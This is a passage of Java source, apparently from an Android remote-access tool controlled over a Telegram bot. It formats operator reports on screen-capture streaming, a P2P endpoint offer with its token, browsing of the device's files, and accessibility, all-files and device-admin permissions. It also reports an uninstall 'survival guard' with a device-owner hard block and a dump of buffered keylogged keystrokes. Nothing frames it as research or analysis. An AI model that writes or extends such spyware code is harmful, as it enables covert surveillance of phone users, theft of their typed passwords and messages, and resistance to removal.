                + "Capture   " + (cap ? "🟢 running" : "⚪ stopped") + "\n"
                + "Frames    " + st.optLong("frames", 0) + "\n"
                + "Quality   " + st.optInt("quality", 0) + "%\n"
                + "Rate      " + st.optInt("fpsTarget", 0) + " fps target\n"
                + (st.has("transport")
                ? TgFormat.pre(TgFormat.json(st.optJSONObject("transport"))) : "");
    }

    public static String streamStatText() {
        return "📊 " + TgFormat.bold("Stream") + "\n"
                + TgFormat.pre(TgFormat.json(P2PSession.status()));
    }

    public static String offerText() {
        JSONObject o = new JSONObject();
        try {
            o.put("p2p", P2PSession.status());
            o.put("token", Config.p2pToken());
        } catch (Throwable ignored) {
        }
        return "🔗 " + TgFormat.bold("Endpoint offer") + "\n"
                + "Give this to the viewer:\n" + TgFormat.pre(TgFormat.json(o));
    }

    private static String filesText(String path, JSONObject listing) {
        AWAIT_EXTRA.put(0L, path);
        StringBuilder b = new StringBuilder();
        b.append("📁 ").append(TgFormat.code(path)).append("\n");
        b.append("━━━━━━━━━━━━━━━━━━\n");

        JSONArray entries = listing.optJSONArray("entries");
        if (entries == null) {
            b.append("(empty)");
            return b.toString();
        }
        int n = Math.min(entries.length(), 60);
        for (int i = 0; i < n; i++) {
            JSONObject e = entries.optJSONObject(i);
            if (e == null) continue;
            String name = e.optString("name", "?");
            boolean dir = e.optBoolean("dir", false);
            b.append(dir ? "📂 " : "📄 ")
                    .append(TgFormat.esc(name));
            if (!dir) b.append("  ").append(TgFormat.bytes(e.optLong("size", 0)));
            b.append('\n');
        }
        if (entries.length() > n) {
            b.append("… +").append(entries.length() - n).append(" more\n");
        }
        return b.toString();
    }

    public static String permsText() {
        JSONObject s = PermGate.summary(App.ctx());
        return "🔐 " + TgFormat.bold("Permissions") + "\n"
                + "━━━━━━━━━━━━━━━━━━\n"
                + TgFormat.pre(TgFormat.json(s)) + "\n"
                + "Accessibility  " + (NexusAccessibility.isConnected() ? "🟢" : "🔴") + "\n"
                + "All files      " + (DeviceInfo.hasAllFiles() ? "🟢" : "🔴") + "\n"
                + "Admin          " + (NexusAdmin.isActive(App.ctx()) ? "🟢" : "🔴");
    }

    public static String guardText() {
        Context ctx = App.ctx();
        JSONObject o = NexusAdmin.snapshot(ctx);
        try {
            o.put("guard", UninstallGuard.status());
        } catch (Throwable ignored) {
        }
        return "🛡 " + TgFormat.bold("Survival guard") + "\n"
                + "━━━━━━━━━━━━━━━━━━\n"
                + TgFormat.pre(TgFormat.json(o)) + "\n"
                + (NexusAdmin.isActive(ctx) ? "🟢 Device admin active"
                : "🔴 Device admin inactive")
                + (NexusAdmin.isOwner(ctx) ? "\n🟢 Device owner — hard block available" : "");
    }

    public static String keylogText() {
        JSONArray arr = Keylog.dump(30, null, null);
        return "🔑 " + TgFormat.bold("Keylog") + "  (" + Keylog.size() + " buffered)\n"
                + TgFormat.pre(summarizeKeylog(arr));
    }

    private static String summarizeKeylog(JSONArray arr) {
        List<String> lines = new ArrayList<>();
        for (int i = 0; i < arr.length() && i < 40; i++) {
            JSONObject o = arr.optJSONObject(i);
            if (o == null) continue;
            lines.add(o.optString("time", "") + "  " + o.optString("text", ""));
        }
        return joinLines(lines, 40);
    }

    public static String statusText() {
        Context ctx = App.ctx();
        JSONObject o = new JSONObject();
        try {
            o.put("control", TgBot.status());
            o.put("service", CoreService.isRunning());
            o.put("projection", ProjectionService.isRunning());
            o.put("accessibility", NexusAccessibility.isConnected());
            o.put("p2p", P2PSession.status());
            o.put("admin", NexusAdmin.isActive(ctx));
            o.put("uptime", TgFormat.duration(android.os.SystemClock.elapsedRealtime()));
        } catch (Throwable ignored) {
        }
        return "📊 " + TgFormat.bold("Status") + "\n"
                + "━━━━━━━━━━━━━━━━━━\n"
                + TgFormat.pre(TgFormat.json(o));
    }

    /* ------------------------------------------------------------------ */
    /* helpers                                                             */
    /* ------------------------------------------------------------------ */

    private static void answer(TgBot bot, String cbId, String text) {
        if (cbId == null || cbId.isEmpty()) return;
        try {
            bot.api().answerCallback(cbId, text, false);
        } catch (Throwable ignored) {
        }
    }

    private static String joinLines(List<String> lines, int cap) {
        StringBuilder b = new StringBuilder();
        for (int i = 0; i < lines.size() && i < cap; i++) {
            b.append(lines.get(i)).append('\n');
        }
        return b.toString();
    }

    /** Reset per-chat state (called on pairing or restart). */
    public static void resetAll() {
        AWAIT.clear();
        AWAIT_EXTRA.clear();
    }
}
